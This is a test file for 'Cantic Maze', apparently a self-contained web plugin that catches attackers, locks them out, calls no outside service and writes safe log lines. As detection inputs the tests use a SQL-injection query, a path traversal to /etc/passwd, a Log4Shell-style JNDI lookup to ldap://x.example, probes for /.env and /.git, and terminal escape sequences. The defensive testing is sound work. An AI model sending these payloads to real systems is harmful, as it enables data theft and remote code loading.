// A plugin that guards by itself for good. Its owner wants the lock and nobody else in it: it talks to nobody, whatever happens, and says in the website's own log whom it
// locked out. That log is read by people, and what stands in it was partly written by whoever was caught.

import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";

import { afterEach, describe, expect, it, vi } from "vitest";

import { withMaze } from "../src/cloudflare.js";
import { createMaze, HOLD_MS, type MazeContext, type MazeOptions } from "../src/core.js";
import { ALONE, aloneWith, CHECK_PREFIX, createKeys, NO_KEY_AT_ALL, NOT_AT_HOME, SAY_SO_IN_COPIES, withWord, wordIn } from "../src/keys.js";
import { keepingFrom } from "../src/keep.js";
import { lookedAt } from "../src/leaks.js";
import { mazeProxy } from "../src/next.js";
import { mazeNode } from "../src/node.js";
import { settled, visit } from "./helpers.js";

const TRICK = "/api/orders?id=1%27+OR+%271%27%3D%271";
const [CAUGHT, OTHER] = ["203.0.113.9", "198.51.100.7"];
const PYTHON = { "user-agent": "python-requests/2.32" };
const PERSON = { "user-agent": "Mozilla/5.0 (Macintosh) Chrome/143", "sec-fetch-site": "same-origin", "sec-fetch-mode": "cors", "sec-fetch-dest": "empty", "accept-language": "en" };
/** Nobody may be called. Whoever does it all the same is caught at it here. */
const nobody = () => vi.fn(async (input: RequestInfo | URL): Promise<Response> => Promise.reject(new Error(`somebody was called: ${String(input instanceof Request ? input.url : input)}`)));

describe("the word that says so", () => {
    it.each<[string | undefined, string | null]>([
        ["alone", ""],
        ["cs_alone", ""],
        ["ALONE", ""],
        ['"alone"', ""],
        [" alone ", ""],
        ["alone:correct horse battery", "correct horse battery"],
        ["cs_alone: with a gap ", "with a gap"],
        ["alone:", ""],
        ["standalone", null],
        ["alone-ish", null],
        ["cd_alone", null],
        ["off", null],
        ["", null],
        [undefined, null],
    ])("%j", (word, text) => expect(aloneWith(word)).toBe(text));

    const keysOf = (how: { siteKey?: string; site?: string; isAtHome?: boolean; isInCopies?: boolean; isInCluster?: boolean }) => {
        const [fetch, warnings] = [nobody(), [] as string[]];
        const { siteKey, ...rest } = how;
        return { fetch, warnings, keys: createKeys({ siteKey: () => siteKey, endpoint: "https://maze.test", fetch, warn: (line) => void warnings.push(line), ...rest }) };
    };

    it("has nothing asked, nothing answered to whoever asks after the plugin, and nobody told that something is missing", async () => {
        for (const how of [{ siteKey: "alone" }, { site: ALONE }]) {
            const { keys, fetch, warnings } = keysOf(how);
            await keys.look();
            expect([keys.now(), keys.isToCome, keys.isByItself, keys.ring()]).toEqual(["", true, true, undefined]);
            expect(await keys.answer(`${CHECK_PREFIX}0123456789abcdef`, "0".repeat(64))).toBeNull();
            expect([fetch.mock.calls, warnings]).toEqual([[], []]);
        }
    });

    it("guards with something else at every start, and with the same where its owner gave it a text", () => {
        const own = (siteKey: string) => keysOf({ siteKey }).keys.meanwhile;
        expect(own("alone")).toMatch(/^cd_[0-9a-f]{64}$/);
        expect(own("alone")).not.toBe(own("alone"));
        expect(own("alone:a text")).toBe(own("cs_alone:a text"));
        expect(own("alone:a text")).not.toBe(own("alone:another"));
    });

    it("comes before what stands in the website's code, both ways", () => {
        expect(keysOf({ siteKey: "alone", site: `cs_${"1".repeat(32)}` }).keys.isByItself).toBe(true);
        expect(keysOf({ siteKey: `cd_${"1".repeat(64)}`, site: ALONE }).keys).toMatchObject({ isByItself: false });
        const off = keysOf({ siteKey: "off", site: ALONE }).keys;
        expect([off.isByItself, off.meanwhile]).toEqual([false, ""]);
    });

    it("does nothing on somebody's own computer, and says that, unless they set it there", () => {
        const { keys, warnings } = keysOf({ site: ALONE, isAtHome: true });
        expect([keys.meanwhile, keys.meanwhile, warnings]).toEqual(["", "", [NOT_AT_HOME]]);
        expect(keysOf({ siteKey: "alone", isAtHome: true }).keys.meanwhile).not.toBe("");
    });

    it("has nobody asked for a key either where the website's number still stands in its code", async () => {
        const { keys, fetch } = keysOf({ siteKey: "alone", site: `cs_${"1".repeat(32)}` });
        await keys.look();
        expect([keys.ring(), keys.now(), keys.isByItself]).toEqual([undefined, "", true]);
        expect(fetch).not.toHaveBeenCalled();
    });

    it("counts from when it is set, which on many a website is after the plugin was loaded, and is never taken for a key", () => {
        let set: string | undefined;
        const warnings: string[] = [];
        const keys = createKeys({ siteKey: () => set, endpoint: "https://maze.test", fetch: nobody(), warn: (line) => void warnings.push(line) });
        expect([keys.now(), keys.isByItself, keys.meanwhile]).toEqual(["", false, ""]);
        set = "alone:a text of theirs";
        expect([keys.now(), keys.isByItself, keys.meanwhile]).toEqual(["", true, "alone:a text of theirs"]);
        set = `cd_${"1".repeat(64)}`;
        expect([keys.now(), keys.isByItself]).toEqual([set, false]);
        expect(warnings).toEqual([]);
    });

    it.each(["allone", "alone-ish", "my-secret", `cs_${"1".repeat(32)}`])("what is no key is sent to nobody, and its owner is told once: %s", (set) => {
        const { keys, warnings } = keysOf({ siteKey: set });
        expect([keys.now(), keys.now(), keys.isByItself]).toEqual(["", "", false]);
        expect(warnings).toEqual([NO_KEY_AT_ALL]);
    });

    it("says once what to do where a website runs in many copies, and takes their questions for its own once they share a text", () => {
        const many = keysOf({ site: ALONE, isInCopies: true });
        expect([many.keys.meanwhile, many.keys.meanwhile].every((own) => own.startsWith("cd_"))).toBe(true);
        expect([many.warnings, many.keys.isOneOfMany]).toEqual([[SAY_SO_IN_COPIES], true]);
        expect(keysOf({ siteKey: "alone:a text", isInCopies: true }).warnings).toEqual([]);
        expect(keysOf({ site: ALONE, isInCluster: true }).keys.isOneOfMany).toBe(true);
        expect(keysOf({ siteKey: "alone:a text", isInCluster: true }).keys.isOneOfMany).toBe(false);
    });

    it("needs no text where one program starts several processes: whoever is first makes a key, and all of them have it", () => {
        const kept: string[] = [];
        const shelf = { read: () => null, write: () => undefined, share: (key: string) => (kept.length === 0 ? void kept.push(key) : undefined, kept[0]) };
        const one = () => createKeys({ siteKey: () => "alone", endpoint: "https://maze.test", fetch: nobody(), isInCluster: true, shelf });
        const [first, second] = [one(), one()];
        expect(first.meanwhile).toBe(second.meanwhile);
        expect([first.isOneOfMany, second.isOneOfMany]).toEqual([false, false]);
        // Where nothing can be kept, each of them is on its own, and does not ask the others.
        expect(createKeys({ siteKey: () => "alone", endpoint: "https://maze.test", fetch: nobody(), isInCluster: true }).isOneOfMany).toBe(true);
    });

    it("is read and written in one way in all of a website's files, and its owner's own text stays behind it", () => {
        const number = `cs_${"1".repeat(32)}`;
        for (const [text, word] of [['{ site: "cs_alone" }', ALONE], ['{ site: "cs_alone:a-text" }', ALONE], [`CMD ["x", "${number}"]`, number], ["cs_alone:t web:80", ALONE], ["nothing", ""], ["cs_aloneness", ""]]) {
            expect(wordIn(text), text).toBe(word);
        }
        expect(withWord('{ site: "cs_alone:a-text" }', ALONE)).toBe('{ site: "cs_alone:a-text" }');
        expect(withWord('{ site: "cs_alone:a-text" }', number)).toBe(`{ site: "${number}" }`);
        expect(withWord(`cs_alone web, ${number} web`, ALONE)).toBe("cs_alone web, cs_alone web");
    });

    it("stands in the place of the number where the plugin is a server of its own", () => {
        expect(keepingFrom([ALONE, "app:3000"])).toMatchObject({ site: ALONE, place: "app:3000" });
        expect(keepingFrom([ALONE, "--", "gunicorn", "shop:app"])).toMatchObject({ site: ALONE, command: ["gunicorn", "shop:app"] });
    });
});

/** A small shop, and the plugin in front of it. */
function shop(options: Partial<MazeOptions> = {}) {
    const [clock, log, fetch] = [{ at: Date.now() }, [] as string[], nobody()];
    const plugin = createMaze({ siteKey: "cd_made-up", isByItself: true, fetch, now: () => clock.at, warn: (line) => void log.push(line), ...options });
    const isIn = (headers: Headers) => (headers.get("cookie") ?? "").includes("session=");
    const said = (pathname: string, headers: Headers) =>
        pathname === "/pricing" ? new Response("prices") : pathname === "/api/customers" ? Response.json([{ name: "Ana", email: "ana@mail.net" }]) : pathname === "/api/orders" ? Response.json(isIn(headers) ? ["hers"] : { error: "Sign in." }, { status: isIn(headers) ? 200 : 401 }) : new Response("not here", { status: 404 });
    const ask = async (from: string, address: string, headers: Record<string, string> = PYTHON, method = "GET", body?: string) => {
        const request = visit(address, headers, method, body);
        const context: MazeContext = { clientIp: from, answers: true, own: async (asked) => said(asked, new Headers()).status, outside: async (asked) => said(asked, new Headers()) };
        const instead = await plugin.handle(request, context);
        if (instead !== null) {
            return `plugin ${instead.status}`;
        }
        const shown = said(new URL(request.url).pathname, request.headers);
        const look = plugin.lookAt(context);
        const other = look === null ? null : await lookedAt(shown, look);
        await plugin.answered(request, context, other?.status ?? shown.status, [], false, shown.headers.get("content-type") ?? "");
        return `${other === null ? "shop" : "plugin"} ${(other ?? shown).status}`;
    };
    return { plugin, ask, log, fetch, clock };
}
const signedIn = { ...PYTHON, cookie: "session=ana" };

describe("a website where the plugin guards by itself", () => {
    it("locks out as ever, and calls nobody however long it goes on", async () => {
        const { ask, fetch, clock, plugin } = shop();
        expect(await ask(CAUGHT, "/api/orders", signedIn)).toBe("shop 200");
        expect(await ask(CAUGHT, TRICK, signedIn)).toMatch(/^plugin/);
        expect(await ask(CAUGHT, "/api/orders", signedIn)).toBe("plugin 401");
        expect(await ask(CAUGHT, "/api/orders", signedIn, "POST", "{}")).toMatch(/^plugin/);
        expect(await ask(OTHER, "/api/orders", { ...PYTHON, cookie: "session=ben" })).toBe("shop 200");
        for (let hour = 0; hour < 50; hour++) {
            clock.at += 60 * 60_000;
            await ask(OTHER, "/pricing", PERSON);
            await ask(`192.0.2.${hour + 1}`, "/.env");
            await ask(`192.0.2.${hour + 1}`, "/api/customers");
        }
        plugin.passedBy("/login", "somebody");
        await settled();
        expect(fetch).not.toHaveBeenCalled();
    });

    it("calls nobody either where somebody makes it from its parts, with that word or with anything else that is no key", async () => {
        for (const siteKey of ["alone", "alone:a text", "cs_alone", "nonsense"]) {
            const [fetch, log] = [nobody(), [] as string[]];
            const plugin = createMaze({ siteKey, fetch, warn: (line) => void log.push(line) });
            for (const address of ["/", TRICK, "/.env", "/account"]) {
                await plugin.handle(visit(address, PYTHON), { clientIp: CAUGHT, answers: true, own: async () => 200, outside: async () => new Response("public") });
            }
            await plugin.tunnelsHtml({ waits: true });
            await plugin.matches("/.env");
            await settled();
            expect(fetch, siteKey).not.toHaveBeenCalled();
            // By that word it says in the log whom it locked out, as everywhere.
            expect(log.some((line) => line.startsWith("Cantic Maze locked out 203.0.113.9")), siteKey).toBe(siteKey !== "nonsense");
        }
    });

    it("puts nothing of a maze into the website: no way in on a page, nothing in robots.txt, nothing at an address", async () => {
        const { plugin } = shop();
        expect(await plugin.tunnelsHtml({ waits: true })).toBe("");
        expect(await plugin.robots("User-agent: *\n")).toBe("User-agent: *\n");
        expect(await plugin.matches("/.env")).toBe(false);
    });

    it("fills nobody's log: one who takes another name with every request is worth five lines an hour, and pushes nobody out who was held before", async () => {
        const { ask, log, clock } = shop();
        await ask(OTHER, "/.env");
        for (let name = 0; name < 2500; name++) {
            await ask(CAUGHT, "/.env", { "user-agent": `tool-${name}` });
        }
        expect(log).toHaveLength(7);
        expect(log.at(-1)).toBe("Cantic Maze locked out more of them at 203.0.113.9. For an hour nothing more is written down of that address.");
        expect(await ask(OTHER, "/api/orders", signedIn)).toBe("plugin 401");
        clock.at += 61 * 60_000;
        await ask(CAUGHT, "/.env", { "user-agent": "tool-again" });
        expect(log).toHaveLength(8);
    }, 60_000);

    it("says once an hour which addresses of the website it never sees, because there is no private page to say it", async () => {
        const { plugin, log, clock } = shop();
        plugin.passedBy("/login", "one");
        plugin.passedBy("/checkout", "one");
        expect(log).toEqual([expect.stringMatching(/not asked about these addresses of your website: .*\/login/)]);
        clock.at += 2 * 60 * 60_000;
        plugin.passedBy("/account", "one");
        expect(log).toHaveLength(2);
    });

    it("gives nothing away in what it answers: no word that only a server in front would take out", async () => {
        const { plugin } = shop();
        const request = visit(TRICK, { ...PYTHON, "x-real-ip": "1.1.1.1" });
        const answer = await plugin.handle(request, { clientIp: CAUGHT, answers: true, own: async () => 200, outside: async () => new Response("prices", { headers: { "content-type": "text/html" } }) });
        expect(answer).not.toBeNull();
        expect([...(answer?.headers.keys() ?? [])].filter((name) => /accel|maze|cantic|decoy/i.test(name))).toEqual([]);
    });

    it("says in the log whom it locked out and why, once for each, and how to let everybody go the first time", async () => {
        const { ask, log } = shop();
        await ask(CAUGHT, TRICK);
        for (let more = 0; more < 5; more++) {
            await ask(CAUGHT, `/api/orders?id=${more}%27+OR+%271%27%3D%271`);
        }
        await ask(OTHER, "/.env", { "user-agent": "curl/8.7" });
        expect(log).toEqual([
            "Cantic Maze locked out 203.0.113.9 (python-requests/2.32) for 24 hours, because it sent a database command. It isn't told. To let everybody go, restart your site.",
            "Cantic Maze locked out 198.51.100.7 (curl/8.7) for 24 hours, because it asked for /.env. That is only there as bait: nobody who uses your site asks for it.",
        ]);
    });

    it("names somebody again who comes back after their time is over", async () => {
        const { ask, log, clock } = shop();
        await ask(CAUGHT, TRICK);
        clock.at += HOLD_MS + 60_000;
        await ask(CAUGHT, TRICK);
        expect(log).toHaveLength(2);
    });

    it("says another way to let everybody go where its owner gave it a text, because a restart does not", async () => {
        const { ask, log } = shop({ siteKey: "alone:a text" });
        await ask(CAUGHT, TRICK);
        expect(log[0]).toContain('change the text behind "alone:"');
        expect(log[0]).not.toContain("a text ");
    });

    it("says nothing of a person who followed one bad link, and names them after three", async () => {
        const { ask, log } = shop();
        await ask(CAUGHT, TRICK, PERSON);
        expect(log).toEqual([]);
        await ask(CAUGHT, "/pricing?ref=..%2F..%2F..%2Fetc%2Fpasswd", PERSON);
        await ask(CAUGHT, "/pricing?ref=%24%7Bjndi:ldap://x.example/a%7D", PERSON);
        expect(log).toHaveLength(1);
        expect(log[0]).toContain("for an hour");
    });

    it("only says whom it would lock out where it is to watch", async () => {
        const { ask, log } = shop({ hunt: "watch" });
        expect(await ask(CAUGHT, TRICK, signedIn)).toBe("shop 200");
        expect(await ask(CAUGHT, "/api/orders", signedIn)).toBe("shop 200");
        expect(log).toEqual(["Cantic Maze would lock out 203.0.113.9 (python-requests/2.32), because it sent a database command. It only watches, so nothing happened."]);
    });

    it("lets nobody write into the log what they like: one line each, plain letters, and no end to it", async () => {
        const { ask, log } = shop();
        await ask(CAUGHT, "/.env", { "user-agent": `x\u001b[2J\u009b31m ${"y".repeat(500)}` });
        await ask("203.0.113.10", `/.git/${"z".repeat(180)}`, { "user-agent": "a\ttab" });
        expect(log).toHaveLength(2);
        for (const line of log) {
            expect(line).toMatch(/^[\x20-\x7e]+$/);
            expect(line.length).toBeLessThan(420);
        }
    });

    it("locks out what looks like a person's browser as well, and no search engine: it has the list of them that it came with", async () => {
        const { ask } = shop();
        const crawler = { "user-agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)" };
        for (let guess = 0; guess < 45; guess++) {
            await ask(CAUGHT, `/api/guess-${guess}`, PERSON);
            expect(await ask("66.249.66.1", `/api/guess-${guess}`, crawler)).toBe("shop 404");
            await ask("192.0.2.77", `/api/guess-${guess}`, crawler);
        }
        expect(await ask(CAUGHT, "/pricing?x=1", PERSON)).toMatch(/^plugin/);
        expect(await ask(OTHER, "/pricing?x=1", PERSON)).toBe("shop 200");
        expect(await ask("66.249.66.1", "/pricing?x=1", crawler)).toBe("shop 200");
        // From anywhere else that name says nothing.
        expect(await ask("192.0.2.77", "/pricing?x=1", crawler)).toMatch(/^plugin/);
    });

    it("keeps a forgotten list of people back: from programs after a day, and after a week from a browser as well. Its owner says otherwise with a setting", async () => {
        const everybody = JSON.stringify([1, 2, 3].map((id) => ({ id, email: `customer-${id}@mail.net` })));
        const DAY = 24 * 60 * 60_000;
        const asked = async (days: number, options: Partial<MazeOptions> = {}) => {
            const { plugin, ask, log, clock } = shop(options);
            await ask(OTHER, "/pricing", PERSON);
            clock.at += days * DAY;
            const list = async (headers: Record<string, string>, from: string) => {
                const [request, context] = [visit("/api/customers", headers), { clientIp: from, answers: true, own: async () => 200, outside: async () => new Response(everybody) } as MazeContext];
                expect(await plugin.handle(request, context)).toBeNull();
                const look = plugin.lookAt(context);
                return (look === null ? null : await lookedAt(new Response(everybody, { headers: { "content-type": "application/json" } }), look)) === null ? "given" : "kept";
            };
            return [await list(PERSON, "192.0.2.1"), await list(PYTHON, "192.0.2.2"), log.filter((line) => line.includes("keeps back"))];
        };
        expect(await asked(0)).toEqual(["given", "given", []]);
        expect(await asked(2)).toEqual(["given", "kept", []]);
        expect(await asked(8)).toEqual(["kept", "kept", [expect.stringContaining("If it is meant for everybody, set CANTIC_NEVER=/api/customers where your site runs.")]]);
        expect(await asked(8, { never: ["/api/customers"] })).toEqual(["given", "given", []]);
    });

    it("says of an address that gives people's details away that it does, once", async () => {
        const { ask, log } = shop();
        for (const from of [CAUGHT, OTHER, "192.0.2.4"]) {
            await ask(from, "/api/customers");
        }
        expect(log.filter((line) => line.includes("/api/customers gives people's details to whoever asks"))).toHaveLength(1);
    });
});

describe("everywhere it runs", () => {
    let server: Server | undefined;
    afterEach(() => {
        server?.close();
        server = undefined;
        vi.unstubAllEnvs();
    });

    it("in a server in Node, by the word in its code", async () => {
        // The website asks itself what a stranger would see. Anybody else may not be asked.
        const [real, log] = [globalThis.fetch, [] as string[]];
        const fetch = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => (new URL(String(input instanceof Request ? input.url : input)).hostname === "127.0.0.1" ? real(input, init) : Promise.reject(new Error("somebody was called"))));
        const plugin = mazeNode({ site: ALONE, trustProxy: true, fetch: fetch as unknown as typeof globalThis.fetch, warn: (line: string) => void log.push(line) });
        server = createServer((req, res) => void plugin(req, res, () => res.end((req.headers.cookie ?? "").includes("session=") ? "hers" : "public")));
        await new Promise<void>((resolve) => server?.listen(0, "127.0.0.1", resolve));
        const at = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
        const ask = async (from: string, address: string) => (await globalThis.fetch(at + address, { headers: { ...signedIn, "x-forwarded-for": from } })).text();
        expect(await ask(CAUGHT, "/account")).toBe("hers");
        await ask(CAUGHT, TRICK);
        expect([await ask(CAUGHT, "/account"), await ask(OTHER, "/account")]).toEqual(["public", "hers"]);
        // Nobody finds out by asking for it that the plugin is there.
        expect(await ask(OTHER, `${CHECK_PREFIX}0123456789abcdef`)).toBe("hers");
        // It asks the website itself, and nobody else.
        expect(fetch.mock.calls.map(([input]) => new URL(String(input instanceof Request ? input.url : input)).hostname).filter((name) => name !== "127.0.0.1")).toEqual([]);
        expect(log).toHaveLength(1);
    });

    it("behind a server of its owner's it says with the first visitor what to set, because nobody finds that out here, and with it set it locks out", async () => {
        const passes = async (options: object, sent: (from: string) => Record<string, string>) => {
            const log: string[] = [];
            const plugin = mazeNode({ site: ALONE, warn: (line: string) => void log.push(line), ...options });
            server = createServer((req, res) => void plugin(req, res, () => res.end((req.headers.cookie ?? "").includes("session=") ? "hers" : "public")));
            await new Promise<void>((resolve) => server?.listen(0, "127.0.0.1", resolve));
            const at = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
            const ask = async (from: string, address: string) => (await globalThis.fetch(at + address, { headers: { ...signedIn, ...sent(from) } })).text();
            const shown = [await ask(CAUGHT, "/account"), await ask(CAUGHT, TRICK), await ask(CAUGHT, "/account"), await ask(OTHER, "/account")];
            server.close();
            return { shown, log };
        };
        const hint = expect.stringMatching(/^Cantic Maze locks out nobody yet: .+ set CANTIC_TRUST_PROXY=1 where your site runs/);
        for (const sent of [(from: string) => ({ "x-forwarded-for": from }), (from: string) => ({ "x-real-ip": from }), (from: string) => ({ forwarded: `for=${from}` })] as ((from: string) => Record<string, string>)[]) {
            expect(await passes({}, sent)).toEqual({ shown: ["hers", "public", "hers", "hers"], log: [hint] });
        }
        const { shown, log } = await passes({ trustProxy: 1 }, (from) => ({ "x-forwarded-for": from }));
        expect(shown).toEqual(["hers", "public", "public", "hers"]);
        expect(log).toEqual([expect.stringContaining("locked out 203.0.113.9")]);
    });

    it("in Next.js, by the word in its proxy file", async () => {
        const [fetch, log] = [nobody(), [] as string[]];
        vi.stubEnv("NODE_ENV", "production");
        const proxy = mazeProxy({ site: ALONE, fetch, warn: (line: string) => void log.push(line), siteUrl: "http://127.0.0.1:1", trustProxy: true } as never);
        const from = { ...PYTHON, "x-forwarded-for": CAUGHT };
        expect(await proxy(visit("/pricing", from))).toBeUndefined();
        expect(await proxy(visit(TRICK, from))).not.toBeUndefined();
        expect(fetch.mock.calls.map(([input]) => new URL(String(input instanceof Request ? input.url : input)).hostname).filter((name) => name !== "127.0.0.1")).toEqual([]);
        expect(log.filter((line) => line.startsWith("Cantic Maze locked out"))).toHaveLength(1);
    });

    /** One of the many places where a Worker runs, each with a memory of its own. */
    const place = (word: string) => {
        const [fetch, log] = [nobody(), [] as string[]];
        const site = async (request: Request) => new Response((request.headers.get("cookie") ?? "").includes("session=") ? "hers" : "public", { headers: { "content-type": "text/html; charset=utf-8", "set-cookie": "theme=light" } });
        const worker = withMaze({ fetch, origin: site, warn: (line) => void log.push(line) });
        const ask = (from: string, address: string, headers: Record<string, string> = signedIn) => worker.fetch(visit(address, { ...headers, "cf-connecting-ip": from }), { CANTIC_SITE_KEY: word });
        return { ask, fetch, log };
    };

    it("in a Cloudflare Worker by the word in its code, and nobody learns from it that the plugin is there", async () => {
        const [fetch, log] = [nobody(), [] as string[]];
        const worker = withMaze({ fetch, site: ALONE, origin: async (request) => new Response((request.headers.get("cookie") ?? "").includes("session=") ? "hers" : "public"), warn: (line) => void log.push(line) });
        const ask = async (address: string) => (await worker.fetch(visit(address, { ...signedIn, "cf-connecting-ip": CAUGHT }), {})).text();
        expect([await ask("/account"), await ask(TRICK), await ask("/account")]).toEqual(["hers", "public", "public"]);
        expect(await ask(`${CHECK_PREFIX}0123456789abcdef`)).toBe("public");
        expect(fetch).not.toHaveBeenCalled();
    });

    it("in a Cloudflare Worker, which says once that it needs a text to remember by", async () => {
        const { ask, fetch, log } = place("alone");
        await ask(CAUGHT, TRICK);
        expect([await (await ask(CAUGHT, "/account")).text(), await (await ask(OTHER, "/account")).text()]).toEqual(["public", "hers"]);
        expect(fetch).not.toHaveBeenCalled();
        expect(log.filter((line) => line === SAY_SO_IN_COPIES)).toHaveLength(1);
    });

    it("and with a text of its owner's one place knows whom another locked out, from any address, as long as they keep the mark they were given, and with another text it does not", async () => {
        const first = place("alone:a text");
        const answers = [await first.ask(CAUGHT, TRICK), await first.ask(CAUGHT, "/pricing?x=1")];
        const cookies = answers.flatMap((answer) => answer.headers.getSetCookie()).map((line) => line.split(";")[0]);
        const mark = cookies.find((pair) => !pair.startsWith("theme="));
        expect(mark).toBeDefined();
        const back = { ...signedIn, cookie: `session=ana; ${mark}` };
        expect(await (await place("alone:a text").ask("192.0.2.200", "/account", back)).text()).toBe("public");
        expect(await (await place("alone:another").ask("192.0.2.200", "/account", back)).text()).toBe("hers");
        // Without that mark they are somebody new to it. What we say of this mode says so.
        expect(await (await place("alone:a text").ask("192.0.2.200", "/account")).text()).toBe("hers");
        expect(first.log.some((line) => line === SAY_SO_IN_COPIES)).toBe(false);
    });
});
